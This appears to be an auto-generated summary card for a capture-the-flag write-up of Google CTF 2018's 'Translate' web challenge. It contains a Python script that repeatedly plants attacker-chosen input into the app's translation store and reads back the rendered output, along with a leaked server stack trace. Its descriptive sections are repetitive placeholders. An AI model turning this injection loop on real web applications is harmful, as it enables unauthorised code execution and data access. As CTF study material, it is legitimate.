# Translate (web 246p, 33 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-71FB408926D5DFC2`
> Repository: p4-team/ctf
> Original path: 2018-06-23-google-ctf/web_translate/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-06-23-google-ctf/web_translate/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2018 06 23 Google CTF
**Difficulty:** 

## Description

Public 2018 06 23 google ctf write-up for Translate (web 246p, 33 solved).

## Concept

Public 2018 06 23 google ctf write-up for Translate (web 246p, 33 solved).

## Objective

Reproduce the documented solution for Translate (web 246p, 33 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import re
import urllib

import requests

s = requests.session()

def add_exploit(command):
    s.get("http://translate.ctfcompetition.com:1337/add?lang=fr&word=not_found&translated=" + urllib.quote_plus(command))

def check_output():
    data = s.get("http://translate.ctfcompetition.com:1337/?query=dupa&lang=fr").text
    pattern = re.findall('\s*(.*?)\s*', data, re.DOTALL)
    if len(pattern) == 1:
        return pattern[0]
    else:
        return data

def main():
    while True:
        command = raw_input("> ")
        add_exploit(command)
        print(check_output())
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
Error: ENOENT: no such file or directory, open './i18n/z.json'
    at Object.fs.openSync (fs.js:646:18)
    at Object.fs.readFileSync (fs.js:551:33)
    at Object.load (/usr/local/chall/srcs/restricted_fs.js:9:20)
    at app.get (/usr/local/chall/srcs/server.js:158:57)
    at Layer.handle [as handle_request] (/usr/local/chall/node_modules/express/lib/router/layer.js:95:5)
    at next (/usr/local/chall/node_modules/express/lib/router/route.js:137:13)
    at Route.dispatch (/usr/local/chall/node_modules/express/lib/router/route.js:112:3)
    at Layer.handle [as handle_request] (/usr/local/chall/node_modules/express/lib/router/layer.js:95:5)
    at /usr/local/chall/node_modules/express/lib/router/index.js:281:22
    at Function.process_params (/usr/local/chall/node_modules/express/lib/router/index.js:335:12)

## Source

- Repository: `p4-team/ctf`
- Path: `2018-06-23-google-ctf/web_translate/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-06-23-google-ctf/web_translate/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
